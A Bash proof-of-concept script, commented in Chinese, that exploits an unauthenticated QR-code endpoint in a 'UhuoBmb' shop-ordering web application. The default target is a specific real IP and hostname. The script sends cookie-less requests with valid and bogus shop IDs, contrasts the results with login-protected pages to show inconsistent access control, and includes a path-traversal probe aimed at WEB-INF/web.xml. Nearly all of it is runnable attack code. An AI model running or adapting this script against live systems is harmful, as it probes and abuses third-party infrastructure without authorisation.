#!/usr/bin/env bash
# UhuoBmb /UhuoBmb/downloadQRCodeShop.jsp 未授权生成店铺点单二维码
# 用法: bash uhuobmb_downloadQRCodeShop_unauth.sh [源站IP] [Host头]
# 例:   bash uhuobmb_downloadQRCodeShop_unauth.sh 47.101.41.163 shop.icaipu.cn
set -u
IP="${1:-47.101.41.163}"
HOSTHDR="${2:-shop.icaipu.cn}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
OUT="./out_uhuobmb_qr"; mkdir -p "$OUT"

probe() { # $1=base $2=sid $3=sname $4=tag  (全程不带 Cookie)
  local d="$OUT/$4.hdr"
  curl -sSk --noproxy '*' -A "$UA" -H "Host: $HOSTHDR" -D "$d" -o "$OUT/$4.bin" \
       "$1/UhuoBmb/downloadQRCodeShop.jsp?sid=$2&sname=$3"
  echo "== [$4] $1 sid=$2 sname=$3"
  grep -iE '^(HTTP/|Content-Type|Content-Length|Content-Disposition)' "$d" | tr -d '\r'
  echo -n "magic: "; xxd -p -l 4 "$OUT/$4.bin" 2>/dev/null || od -An -tx1 -N4 "$OUT/$4.bin"
  file "$OUT/$4.bin"
  echo
}

echo "### 1) 正常 sid 与不存在的 sid —— 预期都出 PNG(200)"
probe "http://$IP"        "1"        "t" "vhost_sid1"
probe "http://$IP"        "99999999" "t" "vhost_sid_bogus"
probe "http://$IP:8080"   "1"        "t" "8080_sid1"

echo "### 2) sid 缺失 —— 预期 500（证明只校验参数存在性，不校验会话）"
curl -sSk --noproxy '*' -A "$UA" -H "Host: $HOSTHDR" -o /dev/null -w 'sid 缺失: %{http_code}\n' \
     "http://$IP/UhuoBmb/downloadQRCodeShop.jsp"

echo "### 3) 同应用其它页对照 —— 预期 302 → bmb_login.jsp（鉴权策略不一致）"
for p in bmb_role_security.jsp main.jsp; do
  curl -sSk --noproxy '*' -A "$UA" -H "Host: $HOSTHDR" -o /dev/null \
       -w "$p: %{http_code} -> %{redirect_url}\n" "http://$IP/UhuoBmb/$p"
done

echo "### 4) sname 未净化（仅影响 Content-Disposition，无实际路径穿越读取）"
probe "http://$IP" "1" "../../../../WEB-INF/web.xml" "sname_traversal"

echo "### 判据: 1) 三条 200 + application/png + 89504e47 + 500x500；2) sid 缺失 500；3) 对照页 302"